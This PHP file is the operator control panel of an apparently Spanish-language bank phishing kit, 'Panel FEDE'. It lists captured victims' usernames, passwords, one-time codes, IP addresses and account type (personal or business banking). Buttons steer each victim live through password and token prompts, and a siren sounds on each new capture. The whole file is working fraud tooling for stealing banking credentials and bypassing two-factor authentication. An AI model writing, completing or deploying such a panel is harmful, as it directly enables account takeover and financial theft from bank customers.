<?php
session_start();
if(empty($_SESSION['ok'])){ header('Location: guard.php'); exit; }
require __DIR__ . '/db.php';
$frag = isset($_GET['frag']);
if(!$frag){ ?><!DOCTYPE html>
<html lang="es"><head><meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Panel FEDE</title>
<style>
body{margin:0;font-family:"Segoe UI",Arial,sans-serif;background:#0f1115;color:#e6e7ea;font-size:14px}
header{position:sticky;top:0;display:flex;gap:8px;align-items:center;padding:10px 14px;background:#15181e;border-bottom:1px solid #262b34;flex-wrap:wrap}
h1{font-size:15px;margin:0;color:#fff}
.cuenta{background:#007550;border-radius:20px;padding:2px 9px;font-size:12px;font-weight:700}
.sep{flex:1}
.btn{border:1px solid #2e343e;background:#1b1f26;color:#d7d9de;border-radius:7px;padding:6px 10px;font-size:12px;cursor:pointer;font-weight:600}
.btn.verde{background:#007550;border-color:#007550;color:#fff}
.btn.rojo{background:#7f1d1d;border-color:#7f1d1d;color:#fff}
.btn.azul{background:#1d4ed8;border-color:#1d4ed8;color:#fff}
main{padding:12px;display:grid;grid-template-columns:repeat(auto-fill,minmax(330px,1fr));gap:10px}
.card{background:#161a20;border:1px solid #262b34;border-left:4px solid #007550;border-radius:10px;padding:12px}
.card.bloq{opacity:.7;border-left-color:#b42318}
.top{display:flex;justify-content:space-between;margin-bottom:8px}
.estado{font-size:10.5px;font-weight:700;padding:3px 7px;border-radius:20px;background:#232a33;color:#9aa2b1}
.estado.ok{background:rgba(0,117,80,.2);color:#37c98a}
.estado.mal{background:rgba(180,35,24,.2);color:#ff7b72}
.fila{display:flex;gap:8px;align-items:center;padding:5px 0;border-bottom:1px solid #20252d}
.k{width:60px;color:#7d8492;font-size:11.5px}
.v{flex:1;word-break:break-all;font-family:Consolas,monospace;color:#fff}
.cp{border:0;background:#232a33;color:#9aa2b1;border-radius:5px;padding:3px 7px;font-size:11px;cursor:pointer}
.acciones{display:flex;flex-wrap:wrap;gap:5px;margin-top:9px}
.vacio{grid-column:1/-1;text-align:center;color:#6b7280;padding:40px}
</style></head><body>
<header><h1>Panel FEDE</h1><span class="cuenta" id="cuenta">0</span><span class="sep"></span>
<button class="btn" id="sonido">Sirena: ON</button>
<button class="btn" onclick="accion('limpiar')">Limpiar</button>
<form method="post" action="guard.php" style="margin:0"><input type="hidden" name="salir" value="1"><button class="btn rojo">Salir</button></form></header>
<main id="lista"><div class="vacio">Cargando...</div></main>
<div class="aviso" id="aviso"></div>
<script>
<?php }
$accion = $_POST['accion'] ?? '';
$id = (int)($_POST['id'] ?? 0);
if($accion && !$frag){
  $pdo = db();
  if($accion === 'limpiar'){ $pdo->exec("DELETE FROM capturas"); }
  elseif($accion === 'eliminar' && $id){ $pdo->prepare("DELETE FROM capturas WHERE id=?")->execute([$id]); }
  elseif($id){
    $mapa = ['pedir_clave'=>'pedir_clave','clave_ok'=>'pedir_code','clave_mal'=>'clave_incorrecta','pedir_code'=>'pedir_code','code_ok'=>'finalizar','code_mal'=>'code_incorrecto','relogin'=>'relogin','finalizar'=>'finalizar','bloquear'=>'bloqueado'];
    if(isset($mapa[$accion])){
      $pdo->prepare("UPDATE capturas SET status=?, actualizado=? WHERE id=?")->execute([$mapa[$accion], date('c'), $id]);
    }
  }
  if(!$frag){ header('Location: panel.php'); exit; }
}

ob_start();
$etiquetas = ['verificando'=>'Verificando','pedir_clave'=>'Pide clave','clave_enviada'=>'Clave enviada','clave_incorrecta'=>'Clave mala','pedir_code'=>'Pide código','code_enviado'=>'Código enviado','code_incorrecto'=>'Código malo','relogin'=>'Relogin','finalizar'=>'Finalizado','bloqueado'=>'Bloqueado'];
$filas = db()->query("SELECT * FROM capturas ORDER BY id DESC LIMIT 200")->fetchAll(PDO::FETCH_ASSOC);
if(!$filas){ echo '<div class="vacio">Sin capturas todavía</div>'; }
foreach($filas as $f){
  $st = $f['status'];
  $cls = $st === 'finalizar' ? 'ok' : (in_array($st, ['clave_incorrecta','code_incorrecto','bloqueado']) ? 'mal' : '');
  echo '<div class="card'.($st === 'bloqueado' ? ' bloq' : '').'">';
  echo '<div class="top"><span class="estado '.$cls.'">'.htmlspecialchars($etiquetas[$st] ?? $st).'</span><span class="hora">'.htmlspecialchars(substr((string)$f['creado'], 11, 8)).'</span></div>';
  $campos = ['Usuario'=>$f['usuario'],'Clave'=>$f['clave'],'Código'=>$f['code'],'Método'=>$f['metodo'],'IP'=>$f['ip'],'Banca'=>$f['banca'] == 2 ? 'Empresa' : 'Persona'];
  foreach($campos as $k=>$v){
    if($v === null || $v === '') continue;
    echo '<div class="fila"><span class="k">'.$k.'</span><span class="v">'.htmlspecialchars((string)$v).'</span><button class="cp" data-v="'.htmlspecialchars((string)$v, ENT_QUOTES).'">copiar</button></div>';
  }
  echo '<div class="acciones">';
  echo '<button class="btn" onclick="accion(\'pedir_clave\','.$f['id'].')">Pedir clave</button>';
  echo '<button class="btn verde" onclick="accion(\'clave_ok\','.$f['id'].')">Clave OK</button>';
  echo '<button class="btn rojo" onclick="accion(\'clave_mal\','.$f['id'].')">Clave mala</button>';
  echo '<button class="btn azul" onclick="accion(\'pedir_code\','.$f['id'].')">Pedir token</button>';
  echo '<button class="btn verde" onclick="accion(\'code_ok\','.$f['id'].')">Token OK</button>';
  echo '<button class="btn rojo" onclick="accion(\'code_mal\','.$f['id'].')">Token mal</button>';
  echo '<button class="btn" onclick="accion(\'relogin\','.$f['id'].')">Relogin</button>';
  echo '<button class="btn verde" onclick="accion(\'finalizar\','.$f['id'].')">Finalizar</button>';
  echo '<button class="btn rojo" onclick="accion(\'bloquear\','.$f['id'].')">Bloquear</button>';
  echo '<button class="btn" onclick="accion(\'eliminar\','.$f['id'].')">Borrar</button>';
  echo '</div></div>';
}
$tarjetas = ob_get_clean();
if($frag){ echo $tarjetas; exit; }
?>
var lista = document.getElementById('lista');
var cuenta = document.getElementById('cuenta');
var avisoEl = document.getElementById('aviso');
var sonido = true;
var ultimo = -1;

function avisar(t){ avisoEl.textContent = t; avisoEl.classList.add('on'); setTimeout(function(){ avisoEl.classList.remove('on'); }, 1600); }

function sirena(){
  if(!sonido) return;
  try {
    var ctx = new (window.AudioContext || window.webkitAudioContext)();
    var t0 = ctx.currentTime;
    for(var r=0;r<3;r++){
      var o = ctx.createOscillator(), g = ctx.createGain();
      o.type = 'sawtooth';
      o.frequency.setValueAtTime(620, t0 + r*0.42);
      o.frequency.linearRampToValueAtTime(1150, t0 + r*0.42 + 0.34);
      g.gain.setValueAtTime(0.14, t0 + r*0.42);
      g.gain.exponentialRampToValueAtTime(0.001, t0 + r*0.42 + 0.4);
      o.connect(g); g.connect(ctx.destination);
      o.start(t0 + r*0.42); o.stop(t0 + r*0.42 + 0.42);
    }
  } catch(e){}
}

function cargar(){
  fetch('panel.php?frag=1', {cache:'no-store'})
    .then(function(r){ return r.text(); })
    .then(function(h){
      if(h !== lista.innerHTML) lista.innerHTML = h;
      var n = lista.querySelectorAll('.card').length;
      cuenta.textContent = n;
      if(ultimo >= 0 && n > ultimo) sirena();
      ultimo = n;
    }).catch(function(){});
}

function accion(a, id){
  var d = new FormData();
  d.append('accion', a);
  if(id) d.append('id', id);
  fetch('panel.php?frag=1', {method:'POST', body:d})
    .then(function(r){ return r.text(); })
    .then(function(h){ lista.innerHTML = h; cuenta.textContent = lista.querySelectorAll('.card').length; avisar(a.replace('_',' ')); })
    .catch(function(){ avisar('error'); });
}

lista.addEventListener('click', function(e){
  var b = e.target.closest('.cp');
  if(!b) return;
  navigator.clipboard.writeText(b.dataset.v).then(function(){ avisar('copiado'); });
});

document.getElementById('sonido').addEventListener('click', function(){
  sonido = !sonido;
  this.textContent = 'Sirena: ' + (sonido ? 'ON' : 'OFF');
});

cargar();
setInterval(cargar, 4000);
</script>
</body>
</html>
